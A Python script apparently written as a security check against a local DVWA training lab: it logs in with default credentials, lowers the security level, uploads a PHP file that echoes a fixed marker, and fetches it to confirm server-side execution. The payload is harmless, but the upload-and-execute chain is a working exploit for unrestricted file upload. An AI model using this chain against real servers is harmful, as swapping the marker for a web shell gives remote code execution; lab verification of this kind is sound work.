
import re
import uuid
import requests
from urllib.parse import urljoin

BASE_URL = "http://127.0.0.1:8080"
USERNAME = "admin"
PASSWORD = "password"

session = requests.Session()


def main():
    # Step 1: Open the login page and obtain its security token.
    login_url = urljoin(BASE_URL, "/login.php")
    response = session.get(login_url, timeout=10)
    response.raise_for_status()

    token_match = re.search(
        r'name=["\']user_token["\']\s+value=["\']([^"\']+)',
        response.text
    )

    if not token_match:
        print("ERROR: Could not find the DVWA login token.")
        return

    user_token = token_match.group(1)

    # Step 2: Authenticate to DVWA.
    login_data = {
        "username": USERNAME,
        "password": PASSWORD,
        "Login": "Login",
        "user_token": user_token
    }

    response = session.post(
        login_url,
        data=login_data,
        timeout=10
    )

    if "login.php" in response.url:
        print("ERROR: DVWA authentication failed.")
        return

    session.cookies.set("security", "low")

    print("Authentication: SUCCESS")

    # Step 3: Prepare a harmless PHP file with a fixed marker.
    filename = f"soc-upload-check-{uuid.uuid4().hex[:8]}.php"
    marker = "PHP_UPLOAD_EXECUTION_CONFIRMED"

    php_payload = f'<?php echo "{marker}"; ?>'

    upload_url = urljoin(BASE_URL, "/vulnerabilities/upload/")

    # Step 4: Upload the test file.
    files = {
        "uploaded": (
            filename,
            php_payload,
            "application/x-php"
        )
    }

    data = {
        "Upload": "Upload"
    }

    response = session.post(
        upload_url,
        files=files,
        data=data,
        timeout=10
    )

    print("\nFile Upload Test")
    print("================")
    print(f"Upload HTTP Status: {response.status_code}")

    if filename not in response.text:
        print("Upload confirmation not found.")
        print("Check the DVWA response before proceeding.")
        return

    print("Upload accepted: True")

    # Step 5: Request the uploaded file.
    uploaded_url = urljoin(
        BASE_URL,
        f"/hackable/uploads/{filename}"
    )

    response = session.get(uploaded_url, timeout=10)

    print(f"Execution HTTP Status: {response.status_code}")

    if response.status_code == 200 and marker in response.text:
        print("PHP execution confirmed: True")
        print(f"Execution marker: {marker}")
        print("\nFinding confirmed: unrestricted PHP file upload.")
    else:
        print("PHP execution confirmed: False")
        print("The uploaded file did not return the expected marker.")


if __name__ == "__main__":
    main()
